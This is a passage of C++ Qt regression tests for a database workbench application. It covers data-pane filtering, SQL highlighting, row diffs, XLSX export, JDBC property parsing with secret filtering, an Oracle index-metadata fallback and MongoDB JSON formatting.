        tbl.node.name = tbl.node.object = QStringLiteral("events");
        quesail::TableColumn c;
        c.name = QStringLiteral("id");
        c.type = QStringLiteral("bigint");
        c.nullable = false;
        c.primaryKey = 1;
        tbl.columns = {c};
        const QString sql1 = quesail::createTableSql(mysql, tbl);
        const QString sql2 = quesail::createTableSql(mysql, tbl);
        QCOMPARE(sql1, sql2);
        QVERIFY(sql1.contains(QStringLiteral("CREATE TABLE")));
    }
}

void WorkbenchRegressionTest::testSprintNFilterDefaultsInlineCommentsDdlModeHighlightAndDiff() {
    struct SettingsRestorer {
        const QVariant savedFilter = QSettings().value(QStringLiteral("dataPane/defaultFilterOperator"));
        const QVariant savedInlineComments = QSettings().value(QStringLiteral("tablePane/inlineColumnComments"));
        const QVariant savedDdlMode = QSettings().value(QStringLiteral("sqlPreview/defaultDisplayMode"));
        ~SettingsRestorer() {
            auto restore = [](const QString &key, const QVariant &val) {
                if (val.isValid())
                    QSettings().setValue(key, val);
                else
                    QSettings().remove(key);
            };
            restore(QStringLiteral("dataPane/defaultFilterOperator"), savedFilter);
            restore(QStringLiteral("tablePane/inlineColumnComments"), savedInlineComments);
            restore(QStringLiteral("sqlPreview/defaultDisplayMode"), savedDdlMode);
        }
    } settingsGuard;

    // 1. DataPane default filter operator persistence & cell-to-filter-bar linkage (#16805, #16844)
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        quesail::ConnectionProfile sqlite;
        sqlite.id = QStringLiteral("sprint-n-filter-sqlite");
        sqlite.name = QStringLiteral("SprintNFilter");
        sqlite.driver = quesail::DatabaseKind::SQLite;
        sqlite.database = dir.filePath(QStringLiteral("filter.sqlite"));
        {
            QFile f(sqlite.database);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.close();
        }
        {
            auto db = quesail::connectDatabase(sqlite);
            QVERIFY(db->executeDefinition(
                QStringLiteral("CREATE TABLE items (id INTEGER PRIMARY KEY, name TEXT);"),
                {}, quesail::cancellation()).error.isEmpty());
            QVERIFY(db->executeDefinition(
                QStringLiteral("INSERT INTO items VALUES (1, 'alpha-one');"),
                {}, quesail::cancellation()).error.isEmpty());
        }

        DataPane::setDefaultFilterOperator(quesail::DataFilter::Contains);
        QCOMPARE(DataPane::defaultFilterOperator(), quesail::DataFilter::Contains);
        const auto orderedOps = DataPane::orderedFilterOperations();
        QVERIFY(!orderedOps.isEmpty());
        QCOMPARE(orderedOps.first().second, quesail::DataFilter::Contains);

        quesail::CatalogNode node;
        node.kind = QStringLiteral("table");
        node.name = node.object = QStringLiteral("items");
        quesail::QueryService service;
        DataPane pane(sqlite, node, service, [sqlite] { return sqlite; });
        pane.requestRefresh();
        QTRY_VERIFY_WITH_TIMEOUT(pane.isLoaded(), 5000);

        QCOMPARE(pane.filterOp->itemData(1).toInt(), int(quesail::DataFilter::Contains));
        pane.linkColumnToFilterBar(1, QStringLiteral("alpha"));
        QCOMPARE(pane.filterColumn->currentData().toInt(), 1);
        QCOMPARE(static_cast<quesail::DataFilter>(pane.filterOp->currentData().toInt()),
                 quesail::DataFilter::Contains);
        QCOMPARE(pane.filterValue->text(), QStringLiteral("alpha"));
    }

    // 2. TablePane fields tab inline column name + comment display (#16691)
    {
        TableColumnModel colModel(quesail::DatabaseKind::MySQL);
        quesail::TableColumn c;
        c.name = QStringLiteral("id");
        c.type = QStringLiteral("bigint");
        c.comment = QStringLiteral("主键标识");
        colModel.resetColumns({c});
        QCOMPARE(colModel.data(colModel.index(0, 0), Qt::DisplayRole).toString(), QStringLiteral("id"));
        colModel.setInlineComments(true);
        QCOMPARE(colModel.data(colModel.index(0, 0), Qt::DisplayRole).toString(),
                 QStringLiteral("id — 主键标识"));
        QCOMPARE(colModel.data(colModel.index(0, 0), Qt::EditRole).toString(), QStringLiteral("id"));

        quesail::ConnectionProfile mysql;
        mysql.id = QStringLiteral("sprint-n-tbl-mysql");
        mysql.driver = quesail::DatabaseKind::MySQL;
        mysql.database = QStringLiteral("app");
        quesail::CatalogNode tblNode;
        tblNode.kind = QStringLiteral("table");
        tblNode.database = QStringLiteral("app");
        tblNode.name = tblNode.object = QStringLiteral("orders");
        TablePane pane(mysql, tblNode, false);
        auto *inlineBtn = pane.findChild<QToolButton *>(QStringLiteral("tableInlineColumnComments"));
        QVERIFY(inlineBtn != nullptr);
        QVERIFY(inlineBtn->isCheckable());
    }

    // 3. SqlReadOnlyView DDL display mode toggle & persisted default (#16751)
    {
        SqlReadOnlyView::setDefaultDisplayMode(SqlReadOnlyView::DdlDisplayMode::Formatted);
        QCOMPARE(SqlReadOnlyView::defaultDisplayMode(), SqlReadOnlyView::DdlDisplayMode::Formatted);
        SqlReadOnlyView::setDefaultDisplayMode(SqlReadOnlyView::DdlDisplayMode::Raw);
        QCOMPARE(SqlReadOnlyView::defaultDisplayMode(), SqlReadOnlyView::DdlDisplayMode::Raw);

        auto *view = new SqlReadOnlyView;
        view->setDatabaseKind(quesail::DatabaseKind::MySQL);
        const QString rawSql = QStringLiteral("create table t(id int,name varchar(32));");
        view->setSourceSql(rawSql);
        QCOMPARE(view->displayMode(), SqlReadOnlyView::DdlDisplayMode::Raw);
        QCOMPARE(view->toPlainText(), rawSql);
        QCOMPARE(view->sourceSql(), rawSql);

        QScopedPointer<QWidget> panel(view->withActions(true));
        QVERIFY(panel->findChild<QToolButton *>(QStringLiteral("sqlPreviewRawMode")) != nullptr);
        QVERIFY(panel->findChild<QToolButton *>(QStringLiteral("formatSqlPreview")) != nullptr);
        QVERIFY(panel->findChild<QToolButton *>(QStringLiteral("sqlPreviewSetDefaultMode")) != nullptr);
    }

    // 4. Separate highlight colors for schema qualifiers and table aliases (#16599)
    {
        const QString sql = QStringLiteral(
            "SELECT u.id FROM public.users AS u JOIN sales.orders o ON u.id = o.user_id");
        struct SpanColor { int start; int len; QColor color; };
        QVector<SpanColor> spans;
        applySqlBlockColors(sql, quesail::DatabaseKind::PostgreSQL, false,
                            [&](int start, int len, const QColor &color) {
                                spans.append({start, len, color});
                            });
        auto colorForToken = [&](const QString &needle, int fromPos = 0) -> QColor {
            const int idx = sql.indexOf(needle, fromPos);
            for (const auto &s : std::as_const(spans)) {
                if (s.start == idx && s.len == needle.size())
                    return s.color;
            }
            return {};
        };
        const QColor kwColor = colorForToken(QStringLiteral("SELECT"));
        const QColor publicColor = colorForToken(QStringLiteral("public"));
        const QColor salesColor = colorForToken(QStringLiteral("sales"));
        const QColor uQualColor = colorForToken(QStringLiteral("u"), sql.indexOf(QStringLiteral("u.id")));
        const QColor uDeclColor = colorForToken(QStringLiteral("u"), sql.indexOf(QStringLiteral("AS u")) + 3);
        const QColor oDeclColor = colorForToken(QStringLiteral("o"), sql.indexOf(QStringLiteral("orders o")) + 7);
        const QColor oQualColor = colorForToken(QStringLiteral("o"), sql.indexOf(QStringLiteral("o.user_id")));
        QCOMPARE(publicColor, QColor(QStringLiteral("#7c3aed")));
        QCOMPARE(salesColor, QColor(QStringLiteral("#7c3aed")));
        QCOMPARE(uQualColor, QColor(QStringLiteral("#b45309")));
        QCOMPARE(uDeclColor, QColor(QStringLiteral("#b45309")));
        QCOMPARE(oDeclColor, QColor(QStringLiteral("#b45309")));
        QCOMPARE(oQualColor, QColor(QStringLiteral("#b45309")));
        QCOMPARE(kwColor, QColor(QStringLiteral("#315bb0")));
        QVERIFY(publicColor != uQualColor);
        QVERIFY(uQualColor != kwColor);
    }

    // 5. DataComparePane side-by-side Git-style row diff inspector (#16530)
    {
        quesail::DataCompareResult cmp;
        cmp.columns = {QStringLiteral("id"), QStringLiteral("name"), QStringLiteral("email")};
        cmp.keyColumns = {QStringLiteral("id")};

        quesail::DataRowDiff diffRow;
        diffRow.kind = quesail::DataRowDiffKind::Different;
        diffRow.keyValues = {1};
        diffRow.sourceValues = {1, QStringLiteral("Alice"), QStringLiteral("a@example.com")};
        diffRow.targetValues = {1, QStringLiteral("Alice2"), QStringLiteral("a@example.com")};
        diffRow.changedColumns = {1};

        quesail::DataRowDiff srcOnly;
        srcOnly.kind = quesail::DataRowDiffKind::OnlyInSource;
        srcOnly.keyValues = {2};
        srcOnly.sourceValues = {2, QStringLiteral("Bob"), QStringLiteral("b@example.com")};

        quesail::DataRowDiff dstOnly;
        dstOnly.kind = quesail::DataRowDiffKind::OnlyInTarget;
        dstOnly.keyValues = {3};
        dstOnly.targetValues = {3, QStringLiteral("Carol"), QStringLiteral("c@example.com")};

        cmp.diffs = {diffRow, srcOnly, dstOnly};

        const auto allFields = DataComparePane::buildRowSideBySideDiff(cmp, 0, false);
        QCOMPARE(allFields.size(), 3);
        QVERIFY(!allFields.at(0).changed);
        QVERIFY(allFields.at(1).changed);
        QCOMPARE(allFields.at(1).sourceValue, QStringLiteral("Alice"));
        QCOMPARE(allFields.at(1).targetValue, QStringLiteral("Alice2"));
        QVERIFY(!allFields.at(2).changed);

        const auto changedOnly = DataComparePane::buildRowSideBySideDiff(cmp, 0, true);
        QCOMPARE(changedOnly.size(), 1);
        QCOMPARE(changedOnly.first().column, QStringLiteral("name"));

        const auto srcFields = DataComparePane::buildRowSideBySideDiff(cmp, 1, false);
        QCOMPARE(srcFields.at(1).targetValue, QStringLiteral("—"));

        const auto dstFields = DataComparePane::buildRowSideBySideDiff(cmp, 2, false);
        QCOMPARE(dstFields.at(1).sourceValue, QStringLiteral("—"));

        QVector<quesail::ConnectionProfile> profiles;
        DataComparePane cmpPane(&profiles, [](const QString &) -> std::optional<quesail::ConnectionProfile> {
            return std::nullopt;
        });
        QVERIFY(cmpPane.findChild<QToolButton *>(QStringLiteral("toggleSideBySideDiff")) != nullptr);
        QVERIFY(cmpPane.findChild<QFrame *>(QStringLiteral("dataCompareSideBySidePanel")) != nullptr);
        auto *sideTable = cmpPane.findChild<QTableWidget *>(QStringLiteral("dataCompareSideBySideTable"));
        QVERIFY(sideTable != nullptr);
        QCOMPARE(sideTable->columnCount(), 4);
    }
}

void WorkbenchRegressionTest::testSprintNBugRegressions() {
    // Bug #16782, #16754, #16677: Filter + ORDER BY concatenation avoids duplicate columns,
    // preserves active sort state across data commits, and clears dirty flag cleanly after commit.
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        quesail::ConnectionProfile sqlite;
        sqlite.id = QStringLiteral("sprint-n-bug-sqlite");
        sqlite.name = QStringLiteral("SprintNBug");
        sqlite.driver = quesail::DatabaseKind::SQLite;
        sqlite.database = dir.filePath(QStringLiteral("bug.sqlite"));
        {
            QFile f(sqlite.database);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.close();
        }
        {
            auto db = quesail::connectDatabase(sqlite);
            QVERIFY(db->executeDefinition(
                QStringLiteral("CREATE TABLE orders (id INTEGER PRIMARY KEY, worker TEXT, note TEXT);"),
                {}, quesail::cancellation()).error.isEmpty());
            QVERIFY(db->executeDefinition(
                QStringLiteral("INSERT INTO orders VALUES (1, 'XXX-a', 'n1'), (2, 'XXX-b', 'n2'), (3, 'YYY', 'n3');"),
                {}, quesail::cancellation()).error.isEmpty());
        }

        quesail::CatalogNode node;
        node.kind = QStringLiteral("table");
        node.name = node.object = QStringLiteral("orders");

        quesail::DataPageRequest req;
        req.node = node;
        req.pageSize = 50;
        req.filters = {
            {QStringLiteral("worker"), quesail::DataFilter::Contains, QStringLiteral("XXX")},
        };
        req.sortColumn = 0;
        req.descending = true;
        const auto pageRes = quesail::readDataPage(sqlite, req, quesail::cancellation());
        QVERIFY2(pageRes.error.isEmpty(), qPrintable(pageRes.error));
        QCOMPARE(pageRes.result.rows.size(), 2);
        QCOMPARE(pageRes.result.rows.at(0).at(0).toInt(), 2);
        QCOMPARE(pageRes.result.rows.at(1).at(0).toInt(), 1);

        // Duplicate column in explicit sort order must be rejected cleanly
        quesail::DataPageRequest dupReq = req;
        dupReq.sortColumn = -1;
        dupReq.order = {
            {QStringLiteral("id"), true},
            {QStringLiteral("id"), false},
        };
        const auto dupRes = quesail::readDataPage(sqlite, dupReq, quesail::cancellation());
        QVERIFY(!dupRes.error.isEmpty());

        quesail::QueryService service;
        DataPane pane(sqlite, node, service, [sqlite] { return sqlite; });
        pane.page.request.sortColumn = 1;
        pane.page.request.descending = true;
        pane.pending = pane.page.request;
        pane.requestRefresh();
        QTRY_VERIFY_WITH_TIMEOUT(pane.isLoaded(), 5000);
        QCOMPARE(pane.page.request.sortColumn, 1);
        QVERIFY(pane.page.request.descending);

        QVERIFY(pane.model->setData(pane.model->index(0, 2), QStringLiteral("updated"), Qt::EditRole));
        QVERIFY(pane.dirty());

        quesail::DataCommitResult commitOk;
        commitOk.updated = 1;
        (void)pane.applyCommitResult(commitOk);
        QVERIFY(!pane.dirty());
        QCOMPARE(pane.page.request.sortColumn, 1);
        QVERIFY(pane.page.request.descending);
    }

    // Bug #16800: PrestoSql uses Trino-family LIMIT pagination instead of FETCH FIRST
    {
        QVERIFY(quesail::isTrinoFamily(quesail::DatabaseKind::PrestoSql));
        QVERIFY(!quesail::usesOracleSql(quesail::DatabaseKind::PrestoSql));
    }

    // Bug #16839: Table browser integer epoch timestamp column formatting & raw tooltip
    {
        DataGridModel gridModel;
        quesail::TableDefinition def;
        quesail::TableColumn col;
        col.name = QStringLiteral("created_ts");
        col.type = QStringLiteral("bigint");
        def.columns = {col};

        quesail::DataPageResult res;
        res.schema = def;
        res.result.columns = {QStringLiteral("created_ts")};
        res.result.rows = {{QVariant(1700000000LL)}};
        gridModel.setPage(res);
        gridModel.setColumnFormat(0, ResultModel::ColumnDisplayFormat::UnixSecondsUtc);

        const QString display = gridModel.data(gridModel.index(0, 0), Qt::DisplayRole).toString();
        const QString tip = gridModel.data(gridModel.index(0, 0), Qt::ToolTipRole).toString();
        QVERIFY(display.startsWith(QStringLiteral("2023-11-14")));
        QVERIFY(tip.contains(QStringLiteral("原始值: 1700000000")));
    }
}

void WorkbenchRegressionTest::testSprintOMultiSqlProgressHighlightFreqFavoritesXlsxAndJdbcProps() {
    // 1. Multi-SQL statement execution live progress & elapsed reset (#16784, #16762)
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString dbPath = dir.filePath(QStringLiteral("sprint_o_progress.sqlite"));
        {
            QFile f(dbPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
        }
        quesail::ConnectionProfile sqlite;
        sqlite.id = QStringLiteral("sprint-o-progress");
        sqlite.name = QStringLiteral("SprintOProgress");
        sqlite.driver = quesail::DatabaseKind::SQLite;
        sqlite.database = dbPath;

        quesail::QueryService service;
        QSignalSpy progressSpy(&service, &quesail::QueryService::statementProgress);
        QSignalSpy completedSpy(&service, &quesail::QueryService::completed);
        QVERIFY(service.run(sqlite, QStringLiteral("SELECT 1 AS a; SELECT 2 AS b;"), quesail::QueryLimits{}, {}));
        QVERIFY(completedSpy.wait(5000));
        QVERIFY(progressSpy.count() >= 4);

        QueryPane pane({sqlite}, quesail::WorkspaceTabKind::Query);
        pane.summary->setText(QStringLiteral("1 条 · 999 ms"));
        pane.messages->setPlainText(QStringLiteral("stale line"));
        pane.startExecution(false, quesail::TransactionAction::None);
        QCOMPARE(pane.summary->text(), QStringLiteral("正在执行…"));
        QVERIFY(pane.messages->toPlainText().isEmpty());

        quesail::StatementExecutionProgress p1;
        p1.statementIndex = 1;
        p1.totalStatements = 2;
        p1.sqlPreview = QStringLiteral("SELECT 1 AS a");
        p1.completed = false;
        pane.onStatementProgress(p1);
        QVERIFY(pane.summary->text().contains(QStringLiteral("正在执行第 1 / 2 条")));

        p1.completed = true;
        p1.succeeded = true;
        p1.elapsedMs = 12;
        p1.rowOrAffectedCount = 1;
        pane.onStatementProgress(p1);
        QVERIFY(pane.summary->text().contains(QStringLiteral("已执行 1 / 2 条")));
        QVERIFY(pane.messages->toPlainText().contains(QStringLiteral("#1/2 [成功] 12 ms")));
        QCOMPARE(pane.executedStatements().size(), 1);
    }

    // 2. Result highlight-locate search keeping context rows visible (#16798)
    {
        ResultModel model;
        quesail::QueryResult qr;
        qr.columns = {QStringLiteral("id"), QStringLiteral("city")};
        qr.rows = {{1, QStringLiteral("Hangzhou")}, {2, QStringLiteral("Shanghai")}, {3, QStringLiteral("Hangzhou Bay")}};
        model.setResult(qr);
        model.setSearchHighlight(QStringLiteral("hangzhou"), false);
        QCOMPARE(model.rowCount(), 3);
        QCOMPARE(model.searchMatches().size(), 2);
        QCOMPARE(model.currentSearchMatchIndex(), 0);
        const QVariant focusedBg = model.data(model.index(0, 1), Qt::BackgroundRole);
        const QVariant otherBg = model.data(model.index(2, 1), Qt::BackgroundRole);
        QVERIFY(focusedBg.isValid());
        QVERIFY(otherBg.isValid());
        QVERIFY(focusedBg != otherBg);
        QVERIFY(!model.data(model.index(1, 1), Qt::BackgroundRole).isValid());
        const auto nextMatch = model.navigateSearchMatch(1);
        QVERIFY(nextMatch.has_value());
        QCOMPARE(nextMatch->row, 2);
        const auto wrappedMatch = model.navigateSearchMatch(1);
        QVERIFY(wrappedMatch.has_value());
        QCOMPARE(wrappedMatch->row, 0);

        quesail::ConnectionProfile sqlite;
        sqlite.driver = quesail::DatabaseKind::SQLite;
        QueryPane pane({sqlite}, quesail::WorkspaceTabKind::Query);
        auto *locateBtn = pane.findChild<QToolButton *>(QStringLiteral("queryResultLocateSearch"));
        QVERIFY(locateBtn != nullptr);
        QVERIFY(pane.findChild<QLineEdit *>(QStringLiteral("queryResultSearchInput")) != nullptr);
    }

    // 3. Column value frequency analysis & sorting (#16607)
    {
        QVector<QVariant> vals{QStringLiteral("20"), QStringLiteral("3"), QStringLiteral("20"), QVariant(), QStringLiteral("3"), QStringLiteral("3")};
        auto res = quesail::computeValueFrequencies(vals);
        QCOMPARE(res.totalRows, 6);
        QCOMPARE(res.distinctCount, 3);
        QVERIFY(!res.truncated);
        QCOMPARE(res.entries.first().displayValue, QStringLiteral("3"));
        QCOMPARE(res.entries.first().count, 3);

        quesail::sortValueFrequencies(res.entries, quesail::ValueFrequencySort::ValueAsc);
        QVERIFY(res.entries.at(0).isNull);
        QCOMPARE(res.entries.at(1).displayValue, QStringLiteral("3"));
        QCOMPARE(res.entries.at(2).displayValue, QStringLiteral("20"));

        auto capped = quesail::computeValueFrequencies(vals, 4, 2);
        QCOMPARE(capped.totalRows, 4);
        QCOMPARE(capped.distinctCount, 2);
        QVERIFY(capped.truncated);
    }

    // 4. Connection dialog favorites category persistence (#16614)
    {
        QSettings settings;
        const QVariant prev = settings.value(QStringLiteral("connectionDialog/favoriteDrivers"));
        struct Restore {
            QSettings &s;
            QVariant p;
            ~Restore() {
                if (p.isValid()) s.setValue(QStringLiteral("connectionDialog/favoriteDrivers"), p);
                else s.remove(QStringLiteral("connectionDialog/favoriteDrivers"));
            }
        } guard{settings, prev};

        ConnectionDialog::setFavoriteDrivers({quesail::DatabaseKind::MySQL});
        QVERIFY(ConnectionDialog::favoriteDrivers().contains(quesail::DatabaseKind::MySQL));
        QVERIFY(ConnectionDialog::toggleFavoriteDriver(quesail::DatabaseKind::PostgreSQL));
        QVERIFY(ConnectionDialog::favoriteDrivers().contains(quesail::DatabaseKind::PostgreSQL));
        QVERIFY(!ConnectionDialog::toggleFavoriteDriver(quesail::DatabaseKind::PostgreSQL));
        QVERIFY(!ConnectionDialog::favoriteDrivers().contains(quesail::DatabaseKind::PostgreSQL));
        quesail::QueryService svc;
        quesail::ConnectionProfile draft;
        ConnectionDialog dlg(draft, false, {}, svc, nullptr, true);
        auto *favFilterBtn = dlg.findChild<QPushButton *>(QStringLiteral("connectionFavoritesOnly"));
        QVERIFY(favFilterBtn != nullptr);
        QVERIFY(favFilterBtn->isCheckable());
        favFilterBtn->setChecked(true);
        auto *mysqlCard = dlg.findChild<QToolButton *>(QStringLiteral("choose_mysql"));
        auto *pgCard = dlg.findChild<QToolButton *>(QStringLiteral("choose_postgres"));
        QVERIFY(mysqlCard != nullptr && pgCard != nullptr);
        QVERIFY(!mysqlCard->isHidden());
        QVERIFY(pgCard->isHidden());
    }

    // 5. Excel (XLSX) export header styles (#16856)
    {
        quesail::QueryResult qr;
        qr.columns = {QStringLiteral("user_id"), QStringLiteral("status")};
        qr.rows = {{1, QStringLiteral("active")}};

        quesail::ExportOptions optCombined;
        optCombined.xlsxHeaderMode = quesail::XlsxHeaderMode::NameAndComment;
        optCombined.columnComments = {QStringLiteral("用户编号"), QStringLiteral("")};
        QTemporaryDir xlsxDir;
        QVERIFY(xlsxDir.isValid());
        const QString combinedPath = xlsxDir.filePath(QStringLiteral("combined.xlsx"));
        quesail::exportResultFile(combinedPath, qr, quesail::ResultExportFormat::Xlsx,
                                  quesail::DatabaseKind::MySQL, QStringLiteral("users"),
                                  {quesail::cancellation(), {}}, {}, false, {}, optCombined);
        const auto combinedPreview = quesail::readXlsxPreview(combinedPath);
        QCOMPARE(combinedPreview.columns.at(0), QStringLiteral("user_id (用户编号)"));
        QCOMPARE(combinedPreview.columns.at(1), QStringLiteral("status"));

        quesail::ExportOptions optTwoRow;
        optTwoRow.xlsxHeaderMode = quesail::XlsxHeaderMode::TwoRowNameAndComment;
        optTwoRow.columnComments = {QStringLiteral("用户编号"), QStringLiteral("状态")};
        const QString twoRowPath = xlsxDir.filePath(QStringLiteral("two_row.xlsx"));
        quesail::exportResultFile(twoRowPath, qr, quesail::ResultExportFormat::Xlsx,
                                  quesail::DatabaseKind::MySQL, QStringLiteral("users"),
                                  {quesail::cancellation(), {}}, {}, false, {}, optTwoRow);
        const auto twoRowPreview = quesail::readXlsxPreview(twoRowPath);
        QCOMPARE(twoRowPreview.columns, QStringList({QStringLiteral("user_id"), QStringLiteral("status")}));
        QCOMPARE(twoRowPreview.rows.size(), 2);
        QCOMPARE(twoRowPreview.rows.first().at(0).toString(), QStringLiteral("用户编号"));
        QCOMPARE(twoRowPreview.rows.first().at(1).toString(), QStringLiteral("状态"));
    }

    // 6. Structured JDBC driver properties parsing & secret filtering (#16576)
    {
        const QString raw = QStringLiteral("# comment\nuseSSL=false; password=leak; connectTimeout=5000\npwd=secret\ncharacterEncoding=utf8");
        const auto parsed = ConnectionOptionsEditor::parseJdbcDriverProperties(raw);
        QCOMPARE(parsed.size(), 3);
        QCOMPARE(parsed.at(0), qMakePair(QStringLiteral("useSSL"), QStringLiteral("false")));
        QCOMPARE(parsed.at(1), qMakePair(QStringLiteral("connectTimeout"), QStringLiteral("5000")));
        QCOMPARE(parsed.at(2), qMakePair(QStringLiteral("characterEncoding"), QStringLiteral("utf8")));
        const QString formatted = ConnectionOptionsEditor::formatJdbcDriverProperties(
            {{QStringLiteral("password"), QStringLiteral("bad")},
             {QStringLiteral("loginTimeout"), QStringLiteral("15")},
             {QStringLiteral("loginTimeout"), QStringLiteral("30")}});
        QCOMPARE(formatted, QStringLiteral("loginTimeout=30"));

        QWidget host;
        ConnectionOptionsEditor editor(&host);
        quesail::ConnectionProfile jdbc;
        jdbc.driver = quesail::DatabaseKind::CustomJdbc;
        jdbc.advanced.extraOptions = QStringLiteral("fetchSize=200\nuseUnicode=true");
        editor.setProfile(jdbc);
        auto *table = editor.advancedPage->findChild<QTableWidget *>(QStringLiteral("connection_jdbcPropertiesTable"));
        QVERIFY(table != nullptr);
        QCOMPARE(table->rowCount(), 2);
        QCOMPARE(table->item(0, 0)->text(), QStringLiteral("fetchSize"));
        QCOMPARE(table->item(1, 1)->text(), QStringLiteral("true"));
    }
}

void WorkbenchRegressionTest::testSprintOBugFixesAndRegressions() {
    // Bug #16742: Oracle 10g SYS.ALL_INDEXES lacks VISIBILITY column; fallback query succeeds on ORA-00904
    {
        const QString modernSql = quesail::oracleIndexMetadataSql(QStringLiteral("'HR'"), QStringLiteral("'EMP'"), true);
        const QString legacySql = quesail::oracleIndexMetadataSql(QStringLiteral("'HR'"), QStringLiteral("'EMP'"), false);
        QVERIFY(modernSql.contains(QStringLiteral("i.VISIBILITY")));
        QVERIFY(legacySql.contains(QStringLiteral("'VISIBLE' AS VISIBILITY")));
        QVERIFY(!legacySql.contains(QStringLiteral("i.VISIBILITY")));

        struct Oracle10gSpyDatabase final : quesail::Database {
            QStringList executedSql;
            quesail::QueryResult execute(const QString &sql, quesail::QueryLimits,
                                         const quesail::Cancellation &) override {
                executedSql << sql;
                quesail::QueryResult res;
                if (sql.contains(QStringLiteral("SYS.ALL_INDEXES")) &&
                    sql.contains(QStringLiteral("i.VISIBILITY"))) {
                    res.error = QStringLiteral("ORA-00904: \"I\".\"VISIBILITY\": invalid identifier");
                    return res;
                }
                if (sql.contains(QStringLiteral("SYS.ALL_INDEXES")) &&
                    sql.contains(QStringLiteral("'VISIBLE' AS VISIBILITY"))) {
                    res.columns = {QStringLiteral("INDEX_NAME"), QStringLiteral("UNIQUENESS"),
                                   QStringLiteral("INDEX_TYPE"), QStringLiteral("OWNER"),
                                   QStringLiteral("PARTITIONED"), QStringLiteral("VISIBILITY")};
                    res.rows = {{QStringLiteral("IDX_EMP_NAME"), QStringLiteral("NONUNIQUE"),
                                 QStringLiteral("NORMAL"), QStringLiteral("HR"),
                                 QStringLiteral("NO"), QStringLiteral("VISIBLE")}};
                    return res;
                }
                if (sql.contains(QStringLiteral("DBMS_METADATA.GET_DDL"))) {
                    res.columns = {QStringLiteral("DDL")};
                    res.rows = {{QStringLiteral("CREATE INDEX \"HR\".\"IDX_EMP_NAME\" ON \"HR\".\"EMP\" (\"NAME\")")}};
                    return res;
                }
                return res;
            }
            QStringList tables() override { return {}; }
            QString serverVersion() override { return QStringLiteral("10.2.0.5"); }
        };

        Oracle10gSpyDatabase spyDb;
        quesail::ConnectionProfile dmProfile;
        dmProfile.driver = quesail::DatabaseKind::Dameng;
        dmProfile.database = QStringLiteral("HR");
        quesail::TableDefinition def;
        def.node.kind = QStringLiteral("table");
        def.node.schema = QStringLiteral("HR");
        def.node.object = def.node.name = QStringLiteral("EMP");
        quesail::TableColumn c;
        c.name = c.originalName = QStringLiteral("NAME");
        c.type = QStringLiteral("VARCHAR2(64)");
        def.columns = {c};

        quesail::readTableDetails(spyDb, dmProfile, def, quesail::cancellation());
        QVERIFY(def.detailsLoaded);
        QVERIFY(std::any_of(def.objects.cbegin(), def.objects.cend(), [](const quesail::TableObject &o) {
            return o.kind == quesail::TableObjectKind::Index && o.name == QStringLiteral("IDX_EMP_NAME");
        }));
        QVERIFY(std::any_of(spyDb.executedSql.cbegin(), spyDb.executedSql.cend(), [](const QString &s) {
            return s.contains(QStringLiteral("'VISIBLE' AS VISIBILITY"));
        }));
    }

    // Bug #16814, #16866, #16799, #16764: identifier quoting, empty selection safety, and safety analysis
    {
        QCOMPARE(quesail::quoteIdentifier(QStringLiteral("weird`col"), quesail::DatabaseKind::MySQL,
                                          quesail::IdentifierQuoting::Minimal),
                 QStringLiteral("`weird``col`"));
        QCOMPARE(quesail::formatDelimitedTextAsInList(QStringLiteral("   \n\t "), true), QString());
        const auto emptyFreq = quesail::computeValueFrequencies({});
        QCOMPARE(emptyFreq.totalRows, 0);
        QCOMPARE(emptyFreq.distinctCount, 0);
        QVERIFY(!emptyFreq.truncated);
    }
}

void WorkbenchRegressionTest::testSprintPFeatures() {
    // P1: MongoDB JSON view formatting modes & QueryPane toggle controls
    {
        QSettings settings;
        const bool hadMode = settings.contains(QStringLiteral("queryPane/mongoViewMode"));
        const QVariant oldMode = settings.value(QStringLiteral("queryPane/mongoViewMode"));
        const bool hadFmt = settings.contains(QStringLiteral("queryPane/mongoJsonFormat"));
        const QVariant oldFmt = settings.value(QStringLiteral("queryPane/mongoJsonFormat"));
        auto restoreSettings = qScopeGuard([&] {
            if (hadMode)
                settings.setValue(QStringLiteral("queryPane/mongoViewMode"), oldMode);
            else
                settings.remove(QStringLiteral("queryPane/mongoViewMode"));
            if (hadFmt)
                settings.setValue(QStringLiteral("queryPane/mongoJsonFormat"), oldFmt);
            else
                settings.remove(QStringLiteral("queryPane/mongoJsonFormat"));
        });

        quesail::QueryResult mongoRes;
        mongoRes.columns = {QStringLiteral("_id"), QStringLiteral("name"), QStringLiteral("doc")};
        mongoRes.rows = {
            {QStringLiteral("65f1"), QStringLiteral("alpha"), QStringLiteral("{\"count\": 3}")},
            {QStringLiteral("65f2"), QStringLiteral("beta"), QStringLiteral("{\"count\": 7}")},
        };

        bool truncated = false;
        const QString indented = quesail::formatMongoResultJson(
            mongoRes, quesail::MongoJsonFormat::RelaxedIndented, 64 * 1024, &truncated);
        QVERIFY(!truncated);
        QVERIFY(indented.contains(QStringLiteral("\"name\": \"alpha\"")));
        QVERIFY(indented.contains(QLatin1Char('\n')));

        const QString compact = quesail::formatMongoResultJson(
            mongoRes, quesail::MongoJsonFormat::RelaxedCompact, 64 * 1024, &truncated);
        QVERIFY(!truncated);
        QVERIFY(!compact.contains(QLatin1Char('\n')));

        const QString canonical = quesail::formatMongoResultJson(
            mongoRes, quesail::MongoJsonFormat::CanonicalIndented, 64 * 1024, &truncated);
        QVERIFY(!truncated);
        QVERIFY(canonical.contains(QStringLiteral("\"name\"")));

        const QString shell = quesail::formatMongoResultJson(
            mongoRes, quesail::MongoJsonFormat::ShellStyle, 64 * 1024, &truncated);
        QVERIFY(!truncated);
        QVERIFY(shell.contains(QStringLiteral("\"beta\"")));

        const QString ndjson = quesail::formatMongoResultJson(
            mongoRes, quesail::MongoJsonFormat::Ndjson, 64 * 1024, &truncated);
        QVERIFY(!truncated);
        QCOMPARE(ndjson.split(QLatin1Char('\n'), Qt::SkipEmptyParts).size(), 2);

        quesail::QueryResult largeMongoRes = mongoRes;
        for (int i = 0; i < 12; ++i)
            largeMongoRes.rows.append({QStringLiteral("65f%1").arg(i + 3), QStringLiteral("item_%1").arg(i), QStringLiteral("{\"count\": 99}")});
        bool smallTruncated = false;
        const QString clipped = quesail::formatMongoResultJson(
            largeMongoRes, quesail::MongoJsonFormat::RelaxedIndented, 256, &smallTruncated);
